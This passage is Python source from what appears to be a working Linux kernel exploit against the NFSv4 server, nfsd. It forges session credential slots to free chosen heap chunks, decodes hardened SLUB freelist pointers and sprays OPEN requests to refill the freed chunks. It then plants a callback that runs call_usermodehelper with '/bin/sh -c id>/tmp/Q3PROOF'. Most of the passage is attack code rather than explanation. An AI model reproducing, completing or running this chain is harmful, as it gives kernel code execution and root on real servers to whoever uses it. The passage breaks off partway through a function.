                run = longest_run(gi, 0, VIS // CHUNK)
                prow.append(dict(page=page, slot_page=sp,
                                 anchor=sp in anchor_pages,
                                 n_conn=len(conns),
                                 n_dead=len(dead), n_dead_full=len(dfull),
                                 n_dead_u=sum(1 for c in conns if c["self_u"]),
                                 n_dead_pers=sum(1 for c in conns
                                                 if c["self_pers"]),
                                 dead=[dict(o="%#x" % c["o"],
                                            nx="%#x" % c["nx"]) for c in dead[:4]],
                                 n_gi=len(gi), run=run[1],
                                 kind=W.page_kind_of(img, dict(ch.gid_bases))[0],
                                 dead_vis=[c for c in dead
                                           if an["page"] + 0x1000 + c["o"]
                                           < an["page"] + 0x1000 + VIS][:1]))
                if arm and prow[-1]["n_dead"] and an.get("w"):
                    a = arm_anchor_q2(lab, s, an, prow[-1])
                    prow[-1]["arm"] = a
            row = dict(sid=s.sid.hex(), gid0=s.gid0, bound=ok, closed=closed,
                       teardown=prow0,
                       se_flags="%#x" % flags,
                       nsess_pages=len(set(x["page"] for x in m)),
                       slots_per_page=dict(collections.Counter(
                           x["page"] for x in m)),
                       anchors=len(anchors), pages=prow,
                       dead_any=any(p["n_dead"] > 0 for p in prow),
                       dead_anchor=any(p["n_dead"] > 0 and p["anchor"]
                                       for p in prow),
                       dead_full=any(p["n_dead_full"] > 0 for p in prow),
                       dead_u=any(p["n_dead_u"] > 0 for p in prow),
                       dead_pers=any(p["n_dead_pers"] > 0 for p in prow),
                       conn_any=any(p["n_conn"] > 0 for p in prow),
                       dead_vis=any(p["n_dead"] and p.get("arm") and
                                    p["arm"].get("seen") for p in prow),
                       rpc=lab.rpc - r0, secs=round(time.time() - t0, 2),
                       _socks=socks)
            rows.append(row)
            # keep the last socket open on each conn?  close the rest
            for x, st, ops in socks[M:]:
                pass
            for x, st, ops in socks[M:]:
                sock_close(x)
        except (OSError, RuntimeError, socket.timeout) as exc:
            fails += 1
            L("[q2] ABORT %r fails=%d" % (exc, fails))
            time.sleep(0.3)
    for r in rows:
        r.pop("_socks", None)
    return rows


def arm_anchor_q2(lab, s, an, prow):
    """Arm the anchor; from the blob read the dead-conn self-link and derive
    the window base with no slot record at all (V4)."""
    ch, kc = lab.ch, lab.kc
    w, t = an["w"], an["t"]
    taddr = t["addr"]
    ch.store(s, w["i"], F.corrupt_tag(DATALEN))
    ch.store(s, w["i"], F.short_tag(GROUP_INFO))
    after = P.read_slot(kc, taddr)
    if not armed_ok(after):
        try:
            ch.store(s, w["i"], W.Ch.disarm_tag())
        except Exception:                                   # noqa: BLE001
            pass
        return dict(err="arm fields")
    q = after["seqid"]
    st, blob = ch.replay(s, t["i"], q)
    try:
        ch.store(s, w["i"], W.Ch.disarm_tag())
    except Exception:                                       # noqa: BLE001
        pass
    if not blob or len(blob) < DATALEN:
        return dict(err="no blob", status=st)
    b = blob[-DATALEN:] if len(blob) > DATALEN else blob
    page = an["page"] + 0x1000
    truth = taddr + 0x47
    votes = collections.Counter()
    seen = []
    for c in range(0x1000 // CHUNK):
        o = c * CHUNK
        if o >= VIS:
            break
        bo = NXT + o
        cb = q64(b, bo + 0x28)
        if not is_mod(cb):
            continue
        nx, q0, q8 = q64(b, bo + 0x18), q64(b, bo), q64(b, bo + 8)
        addr = page + o
        cands = []
        if nx == addr + 0x18:
            cands.append(("u", nx - 0x18 - NXT - o))
        if q0 == addr:
            cands.append(("pers", q0 - NXT - o))
        if q8 == addr:
            cands.append(("persp", q8 - NXT - o))
        if not cands:
            continue
        for _, cand in cands:
            votes[cand] += 1
        seen.append(dict(o="%#x" % o, nx="%#x" % nx, q0="%#x" % q0,
                         q8="%#x" % q8, cb="%#x" % cb,
                         srcs=[c[0] for c in cands]))
    top = votes.most_common(1)[0] if votes else (None, 0)
    return dict(seen=seen, votes={"%#x" % k: v for k, v in votes.items()},
                top="%#x" % top[0] if top[0] else None,
                top_eq_true=(top[0] == truth) if top[0] else False,
                agree=top[1], status=st)


def mode_q2(a):
    lab = Lab(a)
    out = {}
    if "verify" in a.cells or a.cells == "all":
        out["verify"] = q2_verify(lab)
        v = out["verify"]
        L("[q2/verify] se_conns0=%s new=%s" % (v.get("se_conns_after_create"),
                                               v.get("conn_of_closed_socket")))
        for k in ("t_first_change", "t_dead_sig", "dead_sig", "idle_2s_alive",
                  "churn_t_gone", "churn_replaced"):
            L("[q2/verify] %s=%s" % (k, v.get(k)))
        if v.get("after"):
            L("[q2/verify] after: %s" % v["after"])
        if v.get("before"):
            L("[q2/verify] before: %s" % v["before"])
    if "probe" in a.cells or a.cells == "all":
        out["probe"] = q2_probe(lab)
        pr = out["probe"]
        L("[q2/probe] before=%s" % pr.get("before"))
        L("[q2/probe] first_self=%s nsamples=%s" % (pr.get("first_self"),
                                                    pr.get("n_samples")))
        for sm in pr.get("samples", [])[:12]:
            L("    %s" % sm)
    if "rate" in a.cells or a.cells == "all":
        variants = [tuple(int(x) for x in pair.split(":"))
                    for pair in a.variants.split(",")]
        out["rate"] = {}
        for N, M in variants:
            rows = q2_rate(lab, a.n, N, M, arm=(a.arm > 0),
                           tdcap=getattr(a, "tdcap", 4.0))
            n = len(rows)
            agg = dict(N=N, M=M, n=n,
                       anchor=sum(1 for r in rows if r["anchors"]),
                       conn_any=sum(1 for r in rows if r["conn_any"]),
                       dead_any=sum(1 for r in rows if r["dead_any"]),
                       dead_vis=sum(1 for r in rows if r["dead_vis"]),
                       dead_anchor=sum(1 for r in rows if r["dead_anchor"]),
                       pages=sum(len(r["pages"]) for r in rows),
                       pages_conn=sum(1 for r in rows for p in r["pages"]
                                      if p["n_conn"]),
                       pages_dead=sum(1 for r in rows for p in r["pages"]
                                      if p["n_dead"]),
                       dead_full=sum(1 for r in rows if r["dead_full"]),
                       dead_u=sum(1 for r in rows if r["dead_u"]),
                       dead_pers=sum(1 for r in rows if r["dead_pers"]),
                       bound=sum(r["bound"] for r in rows),
                       closed=sum(r["closed"] for r in rows),
                       slots_per_page=collections.Counter(
                           c for r in rows
                           for c in r["slots_per_page"].values()),
                       kinds=collections.Counter(
                           p["kind"] for r in rows for p in r["pages"]),
                       se_flags=collections.Counter(r["se_flags"]
                                                    for r in rows),
                       teardown=[r["teardown"]["t_teardown"] for r in rows],
                       dead_found=sum(1 for r in rows
                                      if r["teardown"]["dead_found"] >=
                                      r["teardown"]["dead_found"] and
                                      r["teardown"]["dead_found"] > 0))
            out["rate"]["%d:%d" % (N, M)] = dict(agg=agg, rows=rows)
            L("[q2/rate %d:%d] n=%d anchors=%d pages=%d pages_conn=%d "
              "pages_dead=%d conn_any=%s dead_any=%s dead_anchor=%s "
              "dead_vis=%s rpc=%d"
              % (N, M, n, agg["anchor"], agg["pages"], agg["pages_conn"],
                 agg["pages_dead"], pct(agg["conn_any"], n),
                 pct(agg["dead_any"], n), pct(agg["dead_anchor"], n),
                 pct(agg["dead_vis"], n), lab.rpc))
            with open(a.json, "w") as fh:
                json.dump(out, fh, indent=1, default=_js)
    return 0


# ------------------------------------------------------------------ Q3
FUID = 0xF0000000        # forge witness: uid = FUID | victim slot index
CUMH_OFF, SH_OFF = 0x9CDC0, 0x10753D1


def ksym():
    out = {}
    for line in open("/proc/kallsyms"):
        p = line.split()
        if len(p) >= 3:
            out[p[2]] = int(p[0], 16)
    return out


def st_seq(ch, s, i, tag=b"", cachethis=0, flavor=F.AUTH_NULL, cr=None):
    """One SEQUENCE store; bookkeeping identical to W.Ch.store but with a
    chosen cachethis (0 => the kernel returns before the OOB tag copy)."""
    q = (s.seq[i] or 0) + 1
    F.CRED[0] = cr
    try:
        st = ch.seq(s.sid, q, cachethis, i, tag, flavor)
    finally:
        F.CRED[0] = None
    if st in (0, 10067, 11002):
        s.seq[i] = q
        s.safe[i] = True
    return st


def new_sess(ch, n, ngids, uid0=None, prime=True):
    """W.Ch.new_session wrapper with an explicit uid base."""
    return ch.new_session(n, ngids=ngids, uid0=uid0, prime=prime)


def veh_new(lab, n=42, uid0=4242):
    """RULE 1: a dedicated vehicle; AUTH_NULL cachethis=0 (empty tag) then
    AUTH_UNIX cachethis=0 with empty gids (kmalloc-8 group_info, no kmalloc-64
    noise).  Never marked, never armed (variant 1) / armed only as a leak
    source (variant 2)."""
    ch = lab.ch
    s = ch.new_session(n, ngids=0, uid0=uid0, prime=False)
    a = sum(1 for i in range(n)
            if st_seq(ch, s, i, b"", 0, F.AUTH_NULL) == 0)
    b = sum(1 for i in range(n)
            if st_seq(ch, s, i, b"", 0, F.AUTH_UNIX,
                      (uid0 + i, [], b"w%04d" % (i & 0xFFFF))) == 0)
    return dict(s=s, primed=(a, b))


def veh_slots(lab, s):
    sess = lab.finder.find(s.sid, s.n)
    if not sess:
        raise RuntimeError("vehicle session not in kcore")
    m = P.map_slots(lab.kc, sess, s.n)
    for i, x in enumerate(m):
        x["i"] = i
    return sess, m


def cred_safe(lab, x):
    if x["gi"] == 0:
        return True
    try:
        raw = lab.kc.read(x["gi"], 8)
    except ValueError:
        return False
    usage, ng = struct.unpack_from("<iI", raw, 0)
    return 1 <= usage <= 0x1000 and ng == 0


def veh_pairs(m, n=3, gap=2, same_page=False):
    """Disjoint (src, dst) slot pairs with dst = src+0x60; no writer is another
    pair's victim and victims are >= gap slots apart (a forge copy also lands
    on the first 12 bytes of the slot after dst).  same_page=True keeps every
    destination on ONE kmalloc-96 page (the free3 must hit one slab page for
    the LIFO order to be consecutive)."""
    by = {x["addr"]: x for x in m}
    pairs = []
    for x in sorted(m, key=lambda y: y["addr"]):
        d = x["addr"] + SLOT
        if d in by:
            pairs.append((x["i"], by[d]["i"], d))
    if same_page:
        groups = collections.defaultdict(list)
        for pr in pairs:
            groups[pr[2] & ~0xFFF].append(pr)
        if groups:
            best = max(groups.values(), key=len)
            if len(best) >= n:
                pairs = best
    out, used = [], set()
    for pr in pairs:
        if pr[0] in used or pr[1] in used:
            continue
        if any(abs(pr[2] - o[2]) < gap * SLOT for o in out):
            continue
        out.append(pr)
        used.update((pr[0], pr[1]))
        if len(out) >= n:
            break
    return out


def veh_forge(lab, v, targets, tag="F", taglen=64, tail=0, strict=True):
    """targets: [(kind, addr)] in DESCENDING address order.  The pair with the
    lowest destination index gets the highest address, so free_session_slots
    (ascending index) frees descending addresses -> LIFO gives A,S,T."""
    ch, kc = lab.ch, lab.kc
    sess = v["sess"]
    m = v["m"]
    pairs = veh_pairs(m, len(targets), same_page=True)
    if len(pairs) < len(targets):
        pairs = veh_pairs(m, len(targets))
    if len(pairs) < len(targets):
        return None, "only %d pairs" % len(pairs)
    pairs.sort(key=lambda t: t[1])
    plan = []
    for (src, dst, addr), (kind, tgt) in zip(pairs,
                                            sorted(targets, key=lambda t: -t[1])):
        uid = FUID | dst
        if taglen == 42:
            tg = bytearray(42)
            struct.pack_into("<I", tg, 1, uid)          # cr_uid
            struct.pack_into("<I", tg, 5, 0)            # cr_gid
            struct.pack_into("<Q", tg, 9, 0)            # cr_group_info = 0
            struct.pack_into("<I", tg, 0x11, 0)         # cr_flavor
            struct.pack_into("<Q", tg, 0x19, 0)         # cr_raw_principal
            struct.pack_into("<Q", tg, 0x21, tgt)       # cr_principal
            tg[41] = tail & 0xFF                        # cr_targ_princ byte 0
            tg = bytes(tg)
        else:
            tg = W.Ch.forge_tag(tgt, uid=uid)
        st = st_seq(ch, v["s"], src, tg, 1)
        now = P.read_slot(kc, addr)
        plan.append(dict(kind=kind, src=src, dst=dst, addr=addr,
                         target=tgt, uid=uid, st=st, slot=now,
                         ok=(now["gi"] == 0 and now["prin"] == tgt
                             and now["uid"] == uid and now["rawp"] == 0
                             and now["targ"] == 0 and now["gss"] == 0)
                         if strict else
                         (now["gi"] == 0 and now["prin"] == tgt
                          and now["rawp"] == 0)))
    return plan, ""


def veh_safe(lab, v, plan):
    touched = set()
    for p in plan:
        touched.update((p["src"], p["dst"]))
    bad = []
    for x in v["m"]:
        if x["i"] in touched:
            continue
        if not cred_safe(lab, x):
            bad.append((x["i"], "gi"))
        if x["rawp"] or x["targ"] or x["gss"]:
            bad.append((x["i"], "ptr"))
        if x["flags"] & 0x01:
            bad.append((x["i"], "inuse"))
    return bad


def kfree_sig(lab, addr):
    return lab.kc.read(addr + 0x20, 8)


def decode_free(lab, a, nxt):
    """stored = next ^ s->random ^ swab(addr+0x20)."""
    stored = q64(lab.kc.read(a + 0x20, 8), 0)
    sw = int.from_bytes((a + 0x20).to_bytes(8, "little"), "big")
    return stored ^ nxt ^ sw


def freelist_next(lab, a, rnd):
    stored = q64(lab.kc.read(a + 0x20, 8), 0)
    sw = int.from_bytes((a + 0x20).to_bytes(8, "little"), "big")
    return stored ^ rnd ^ sw


# ---- bait page (the A/S/T pad) -------------------------------------------
def bait_triple(lab, gid0=None, n=42):
    """A bait session primed with 14-gid creds; return A<S<T = three
    consecutive LIVE group_infos of the bait on one kmalloc-64 page."""
    s = lab.ch.new_session(n, ngids=NG, gid0=gid0)
    sess = lab.finder.find(s.sid, s.n)
    if not sess:
        return None
    m = P.map_slots(lab.kc, sess, s.n)
    for i, x in enumerate(m):
        x["i"] = i
    live = set(x["gi"] for x in m if x["gi"] > 0xFFF)
    imgs = {}
    bypage = collections.defaultdict(dict)
    for x in m:
        g = x["gi"]
        if g in live and (g & 0x3F) == 0:
            pg = g & ~0xFFF
            if pg not in imgs:
                imgs[pg] = lab.kc.read(pg, 0x1000)
            if not W.gi_try(imgs[pg], g & 0xFFF, {s.gid0: "v"}):
                continue
            bypage[pg][(g & 0xFFF) // CHUNK] = x
    best = None
    for page, ch in bypage.items():
        st, ln = longest_run({c: 1 for c in ch})
        if st is not None and (best is None or ln > best[0]):
            best = (ln, page, st, ch)
    if not best or best[0] < 3:
        return dict(s=s, sess=sess, m=m, ok=False, run=best[0] if best else 0)
    ln, page, st, ch = best
    c0 = st + (ln - 3) // 2
    A, S, T = (page + c0 * CHUNK, page + (c0 + 1) * CHUNK,
               page + (c0 + 2) * CHUNK)
    return dict(s=s, sess=sess, m=m, ok=True, page=page, run=ln, c0=c0,
                A=A, S=S, T=T,
                owners=[ch[c0]["i"], ch[c0 + 1]["i"], ch[c0 + 2]["i"]])


# ---- conn landing (P2) ----------------------------------------------------
def conn_at(lab, addr):
    d = conn_raw(lab.kc, addr)
    if not d or not d["mod"]:
        return None
    return d


def hunt_conn(lab, A, maxsocks=90):
    """Free A first (caller), then one fresh socket per attempt:
    EXCHANGE_ID + CREATE_SESSION(maxreqs=1) -> one nfsd4_conn per transport."""
    ch = lab.ch
    misses = []
    for k in range(maxsocks):
        x = ch.new_sock()
        try:
            clid = ch.exchange_id(x)
            ch.csa[clid] = ch.csa.get(clid, 0) + 1
            st, r, _ = x.call(F.compound(b"", [F.create_session(
                clid, ch.csa[clid], F.CACHED, 1)]))
            st2, ops = F.walk(r)
        except (OSError, RuntimeError):
            misses.append(x)
            continue
        d = conn_at(lab, A)
        if d:
            head = d["xp"] + 0x1E0
            return dict(k=k + 1, sock=x, clid=clid, conn=d, head=head,
                        singleton=(d["nx"] == d["pr"] == A + 0x18),
                        misses=misses)
        misses.append(x)
    return dict(k=maxsocks, sock=None, misses=misses, err="no conn at A")


def build_layouts(q3, A, S, T, cmd=b"id>/tmp/Q3PROOF"):
    kc = q3.lab.kc
    raw = kc.read(A, CHUNK)
    xp = q64(raw, 0x10)
    head = xp + 0x1E0
    la = bytearray(CHUNK)
    la[0:8] = raw[0:8]                       # cn_persession next
    la[8:16] = raw[8:16]                     # cn_persession prev
    la[0x10:0x18] = xp.to_bytes(8, "little")
    la[0x18:0x20] = head.to_bytes(8, "little")
    la[0x20:0x28] = head.to_bytes(8, "little")
    la[0x28:0x30] = q3.cumh.to_bytes(8, "little")
    la[0x34:0x38] = (0x4100).to_bytes(4, "little")
    ls = bytearray(CHUNK)
    ls[0:8] = q3.shptr(T).to_bytes(8, "little")
    ls[8:16] = T.to_bytes(8, "little")
    ls[0x10:0x18] = (T + 0x18).to_bytes(8, "little")
    ls[0x38:0x40] = (0x530000000000).to_bytes(8, "little")
    lt = bytearray(CHUNK)
    lt[0:8] = q3.shptr(T).to_bytes(8, "little")
    lt[8:16] = (T + 0x20).to_bytes(8, "little")
    lt[0x10:0x18] = (T + 0x24).to_bytes(8, "little")
    lt[0x20:0x23] = b"-c\x00"
    lt[0x24:0x24 + len(cmd)] = cmd
    return dict(A=bytes(la), S=bytes(ls), T=bytes(lt))


def make_pay(q3, kind, nonce):
    b = bytearray(q3.layouts[kind])
    if kind == "A":
        b[0x34:0x38] = (0x4100 | (nonce & 0xFFF)).to_bytes(4, "little")
    elif kind == "S":
        b[0x38:0x40] = (0x530000000000 | nonce).to_bytes(8, "little")
    else:
        b[0x23] = (nonce * 7 + 1) & 0xFF
    out = bytes(b)
    q3.payloads[out] = kind
    return out


def kind_at(q3, addr):
    cur = q3.lab.kc.read(addr, CHUNK)
    for pay, kind in q3.payloads.items():
        if pay == cur:
            return kind
    for pay, kind in q3.payloads.items():
        if pay[:0x20] == cur[:0x20] and pay[0x28:] == cur[0x28:]:
            return kind
    return "free" if q3.free_snap.get(addr) == cur else "?"


def spray(q3, targets, maxopen=64):
    """Adaptive order with a re-leak after every OPEN: spray the layout of the
    next unfinished chunk (ascending address A,S,T) and advance only when the
    chunk verifiably holds it."""
    ch = q3.lab.ch
    landing, sent, nonce = {}, 0, 0x100
    wrong = []
    for kind in ("A", "S", "T"):
        addr = targets[kind]
        for _ in range(maxopen):
            if kind_at(q3, addr) == kind:
                break
            pay = make_pay(q3, kind, nonce)
            nonce += 1
            try:
                st = ch.open_name(pay, ch.opensid, ch.opensid)
            except (OSError, RuntimeError) as exc:
                return dict(err=repr(exc), landing=landing, sent=sent)
            sent += 1
            cur = kind_at(q3, addr)
            if cur not in (kind, "?", "free") and cur != "free":
                wrong.append((kind, cur, sent))
            if cur == kind:
                landing[kind] = sent
                break
    return dict(sent=sent, landing=landing, wrong=wrong,
                kinds={k: kind_at(q3, a) for k, a in targets.items()})


class Q3:
    def __init__(self, lab, a):
        self.lab = lab
        self.a = a
        sym = ksym()
        self.cumh = sym["call_usermodehelper_exec_work"]
        self.sh = sym.get("_text", 0) + SH_OFF
        try:
            ok = lab.kc.read(self.sh, 8) == b"/bin/sh\0"
        except ValueError:
            ok = False
        if not ok:
            self.sh = 0
        self.layouts = {}
        self.payloads = {}
        self.free_snap = {}
        self.uidc = 400000

    def shptr(self, t):
        return self.sh or (t + 0x30)

    def one_free(self, target, tag):
        """Free exactly one chunk through a small dedicated vehicle."""
        lab = self.lab
        v = veh_new(lab, 12, uid0=self.uidc)
        self.uidc += 12
        sess, m = veh_slots(lab, v["s"])
        v.update(sess=sess, m=m)
        plan, why = veh_forge(lab, v, [("X", target)], tag)
        if plan is None or not all(p["ok"] for p in plan):
            return dict(err=why or "forge", plan=plan)
        bad = veh_safe(lab, v, plan)
        if bad:
            return dict(err="unsafe %s" % bad[:3], plan=plan)
        before = lab.kc.read(target, CHUNK)
        st = lab.ch.destroy(v["s"].sid)
        time.sleep(0.02)
        after = lab.kc.read(target, CHUNK)
        return dict(destroy=st, freed=(after != before),
                    fp_before=before[0x20:0x28].hex(),
                    fp_after=after[0x20:0x28].hex())


def q3_trial(q3, leakverify=False, broken=False, max_hunt=90):
    lab = q3.lab
    ch = lab.ch
    t0 = time.time()
    out = dict(leakverify=leakverify, broken=broken)
    b = None
    for _ in range(4):
        b = bait_triple(lab)
        if b and b.get("ok"):
            break
    out["bait"] = dict(ok=bool(b and b["ok"]), run=b.get("run") if b else None,
                       page="%#x" % b["page"] if b and b.get("page") else None)
    if not b or not b["ok"]:
        out["err"] = "no bait run>=3"
        return out
    A, S, T = b["A"], b["S"], b["T"]
    out["triple"] = dict(A="%#x" % A, S="%#x" % S, T="%#x" % T,
                         owners=b["owners"])
    # --- P2: free A, land one conn on it
    f1 = q3.one_free(A, "P2F")
    out["free_A"] = f1
    if not f1.get("freed"):
        out["err"] = "A not freed"
        return out
    h = hunt_conn(lab, A, max_hunt)
    out["hunt"] = dict(k=h["k"], singleton=h.get("singleton"),
                       err=h.get("err"))
    if not h.get("sock"):
        out["err"] = "no conn at A"
        for x in h.get("misses", []):
            sock_close(x)
        return out
    out["conn"] = {k: ("%#x" % v if isinstance(v, int) else v)
                   for k, v in h["conn"].items() if k != "raw"}
    # A is a live conn now: S,T must still be live GIs
    out["S_live"] = bool(W.gi_try(lab.kc.read(S, 0x40), 0, {b["s"].gid0: "v"}))
    out["T_live"] = bool(W.gi_try(lab.kc.read(T, 0x40), 0, {b["s"].gid0: "v"}))
    q3.layouts = build_layouts(q3, A, S, T, cmd=b"id>/tmp/Q3PROOF" + b"%d" % (len(q3.payloads) % 10))
    # --- vehicle with three forged victims (T,S,A descending)
    v = veh_new(lab, 42, uid0=q3.uidc)
    q3.uidc += 42
    sess, m = veh_slots(lab, v["s"])
    v.update(sess=sess, m=m)
    vconn = None
    cl = sess_conns(lab.kc, sess)
    if cl:
        vconn = cl[0]
    out["vehicle"] = dict(sid=v["s"].sid.hex(), primed=v["primed"],
                          pairs=len(veh_pairs(m, 3)), conn="%#x" % vconn
                          if vconn else None)
    taglen = 42 if broken else 64
    if leakverify:
        plan_l, lv = veh_leak_forge(q3, v, [("T", T), ("S", S), ("A", A)],
                                    taglen=taglen,
                                    tail=0xFA if broken else 0)
        out["leak"] = lv
        out["forge"] = lv.get("plan")
        if plan_l is None:
            out["err"] = "leak verification rejected (%s)" % lv.get("err")
            # defuse: re-forge anything the failed plan planted, cleanly
            for p in (lv.get("plan") or []):
                try:
                    st_seq(ch, v["s"], p["src"],
                           W.Ch.forge_tag(0, uid=p["uid"]), 1)
                except Exception:                        # noqa: BLE001
                    pass
            return out
        plan = []
        for p in plan_l:
            ad = int(p["addr"], 16) if isinstance(p["addr"], str) else p["addr"]
            tg = int(p["target"], 16) if isinstance(p["target"], str) else p["target"]
            sl = P.read_slot(lab.kc, ad)
            kc_ok = (sl["gi"] == 0 and sl["prin"] == tg
                     and sl["rawp"] == 0 and sl["targ"] == 0
                     and sl["gss"] == 0)
            plan.append(dict(kind=p["kind"], src=p["src"], dst=p["dst"],
                             addr=ad, target=tg,
                             uid=p["uid"], st=p["st"], ok=bool(kc_ok),
                             slot=sl))
        why = ""
        # safety gate: a vehicle is only destroyed when kcore AND the leak
        # agree on every forged cred (a bad cr_principal/cr_targ_princ is an
        # arbitrary kfree / oops)
        if not all(p["ok"] for p in plan):
            out["err"] = "kcore disagrees with the leak -> no DESTROY"
            return out
    else:
        plan, why = veh_forge(lab, v, [("T", T), ("S", S), ("A", A)], "F",
                              taglen=taglen, tail=0xFA if broken else 0,
                              strict=True)
    out["forge"] = None if plan is None else [
        dict(kind=p["kind"], src=p["src"], dst=p["dst"],
             addr="%#x" % p["addr"], target="%#x" % p["target"], st=p["st"],
             ok=p["ok"], gi="%#x" % p["slot"]["gi"],
             prin="%#x" % p["slot"]["prin"], targ="%#x" % p["slot"]["targ"],
             rawp="%#x" % p["slot"]["rawp"], uid="%#x" % p["slot"]["uid"])
        for p in plan]
    if plan is None or not all(p["ok"] for p in plan):
        out["err"] = "forge verification failed (%s)" % (
            why or [p["kind"] for p in plan if not p["ok"]])
        # defuse: re-forge the same destinations cleanly via the same sources
        if plan:
            for p in plan:
                try:
                    st_seq(ch, v["s"], p["src"],
                           W.Ch.forge_tag(0, uid=p["uid"]), 1)
                except Exception:                        # noqa: BLE001
                    pass
        return out
    bad = veh_safe(lab, v, plan)
    out["safe_bad"] = bad
    if bad:
        out["err"] = "unsafe vehicle %s" % bad[:3]
        return out
    # --- ONE one-op DESTROY
    before = {p["addr"]: lab.kc.read(p["addr"], CHUNK) for p in plan}
    t_d = time.time()
    st = ch.destroy(v["s"].sid)
    time.sleep(0.05)
    t_done = time.time()
    out["destroy"] = dict(st=st, secs=round(t_done - t_d, 3))
    free = {}
    for p in plan:
        after = lab.kc.read(p["addr"], CHUNK)
        q3.free_snap[p["addr"]] = after
        free[p["kind"]] = dict(changed=[i for i in range(CHUNK)
                                        if before[p["addr"]][i] != after[i]],
                               fp=after[0x20:0x28].hex())
    out["freed"] = free
    # LIFO chain check
    try:
        rnd = decode_free(lab, A, S)
        rnd2 = decode_free(lab, S, T)
        nxt_ok = (rnd == rnd2)
        chain = [A, S, T]
        cur = T
        tail = []
        while cur and len(tail) < 16:
            tail.append(cur)
            nxt = freelist_next(lab, cur, rnd)
            if not (0xFFFF800000000000 <= nxt < 0xFFFFD00000000000) or nxt in tail:
                break
            cur = nxt
        out["freelist"] = dict(rnd_match=nxt_ok, tail=["%#x" % x for x in tail],
                               head_is_A=None)
    except (ValueError, IndexError):
        out["freelist"] = dict(err=True)
    out["vconn_same_page"] = bool(vconn and (vconn & ~0xFFF) == (A & ~0xFFF))
    # --- OPEN spray, adaptive, re-leak after every OPEN
    sp = spray(q3, {"A": A, "S": S, "T": T})
    out["spray"] = sp
    if vconn:
        try:
            out["vconn_kind"] = kind_at(q3, vconn)
        except ValueError:
            out["vconn_kind"] = "unreadable"
    land = sp.get("landing") or {}
    out["consecutive"] = bool(land.get("S") == land.get("A", -9) + 1 and
                              land.get("T") == land.get("A", -9) + 2)
    out["no_repair"] = sp.get("kinds") == {"A": "A", "S": "S", "T": "T"}
    out["delay"] = land.get("A")
    # park fd X (never closed: closing it would run the forged callback)
    try:
        keep = h["sock"].s.fileno()
        pid = os.fork()
        if pid == 0:
            import signal as _sg
            _sg.signal(_sg.SIGTERM, _sg.SIG_IGN)
            try:
                null = os.open("/dev/null", os.O_RDWR)
                for fd in (0, 1, 2):
                    os.dup2(null, fd)
            except OSError:
                pass
            for fd in range(3, 1024):
                if fd != keep:
                    try:
                        os.close(fd)
                    except OSError:
                        pass
            time.sleep(900)
            os._exit(0)
        out["keeper"] = pid
    except OSError:
        out["keeper"] = None
    for x in h.get("misses", []):
        sock_close(x)
    out["secs"] = round(time.time() - t0, 2)
    return out


def blob_records(blob, uid0, nslots=42):
    """Visible slot records in the 4096-byte leak: blob offset -> fields."""
    recs = {}
    for j in range(0, 70):
        o = ARM_REC_OFF + SLOT * j
        if o + SLOT > len(blob):
            break
        r = W.slot_rec(blob, o)
        if not r:
            continue
        idx = r["uid"] - uid0
        if 0 <= idx < nslots:
            recs[o] = dict(idx=idx, o=o, gi=r["gi"], uid=r["uid"],
                           prin=q64(blob, o + 0x28), targ=q64(blob, o + 0x30),
                           rawp=q64(blob, o + 0x20), gss=q64(blob, o + 0x38),
                           gi_=r["gi"], flags=r["flags"],
                           datalen=r["datalen"])
    return recs


def chunk_view(blob, o):
    return dict(uid=struct.unpack_from("<I", blob, o + 8)[0],
                gid=struct.unpack_from("<I", blob, o + 0xC)[0],
                gi=q64(blob, o + 0x10), flavor=struct.unpack_from(
                    "<I", blob, o + 0x18)[0],
                rawp=q64(blob, o + 0x20), prin=q64(blob, o + 0x28),
                targ=q64(blob, o + 0x30), gss=q64(blob, o + 0x38),
                datalen=struct.unpack_from("<I", blob, o + 0x40)[0],
                flags=blob[o + 0x46])


def veh_leak_forge(q3, v, targets, tag="F", taglen=64, tail=0,
                   strict_leak=True):
    """RULE 2 route: the vehicle's OWN armed slot is the leak source.  Arm a
    writer, find the armed successor from kcore, then forge three DISJOINT
    (writer, victim) pairs that are visible ABOVE the armed successor and check
    every forged cred from the 4096-byte blob.  The arm writer is disarmed
    before any DESTROY."""
    lab = q3.lab
    ch, kc = lab.ch, lab.kc
    s = v["s"]
    m = v["m"]
    by = {x["addr"]: x for x in m}
    out = dict(attempts=[])
    tried = set()
    for att in range(8):
        # candidate arm writer: a slot whose successor is also a slot, chosen
        # so that as many pair-records as possible sit above it
        best = None
        for x in m:
            if x["i"] in tried:
                continue
            d = by.get(x["addr"] + SLOT)
            if not d:
                continue
            above = len([y for y in m if y["addr"] > d["addr"]])
            if best is None or above > best[0]:
                best = (above, x, d)
        if best is None:
            out["err"] = "no adjacent slot pair in the vehicle"
            return None, out
        _, w, t = best
        tried.add(w["i"])
        # skip writers already used as a forge source
        st1 = st_seq(ch, s, w["i"], F.corrupt_tag(DATALEN), 1)
        st2 = st_seq(ch, s, w["i"], F.short_tag(GROUP_INFO), 1)
        tnow = P.read_slot(kc, t["addr"])
        if not armed_ok(tnow) or st1 != 0:
            try:
                st_seq(ch, s, w["i"], W.Ch.disarm_tag(), 1)
            except Exception:                            # noqa: BLE001
                pass
            try:
                st_seq(ch, s, w["i"], W.Ch.disarm_tag(), 1)
            except Exception:                            # noqa: BLE001
                pass
            # make the failed successor destroy-safe before retrying elsewhere
            try:
                st_seq(ch, s, w["i"], W.Ch.disarm_tag(), 1)
            except Exception:                            # noqa: BLE001
                pass
            out["attempts"].append(dict(att=att, w=w["i"], t=t["i"],
                                        err="arm fields"))
            continue
        prev_t = t
        q = tnow["seqid"]
        st, blob = ch.replay(s, t["i"], q)
        if not blob or len(blob) < DATALEN:
            out["attempts"].append(dict(att=att, err="no blob"))
            continue
        b = blob[-DATALEN:] if len(blob) > DATALEN else blob
        recs = blob_records(b, s.uid0, s.n)
        pairs = [(recs[o]["idx"], recs[o + SLOT]["idx"], o + SLOT)
                 for o in sorted(recs) if (o + SLOT) in recs]
        # never touch the armed successor or the slot just above it, and keep
        # victims >= 2 slots apart
        ok = []
        for w_, v_, off in pairs:
            if w_ in (t["i"], w["i"]) or v_ in (t["i"], w["i"],
                                                 t["i"] + 1):
                continue
            if any(abs(off - x[2]) < 2 * SLOT for x in ok):
                continue
            ok.append((w_, v_, off))
        base = t["addr"] + 0x47
        out["attempts"].append(dict(att=att, w=w["i"], t=t["i"],
                                    records=len(recs), pairs=len(pairs),
                                    usable=len(ok), armed=True))
        if len(ok) < len(targets):
            try:
                st_seq(ch, s, w["i"], W.Ch.disarm_tag(), 1)
            except Exception:                            # noqa: BLE001
                pass
            continue
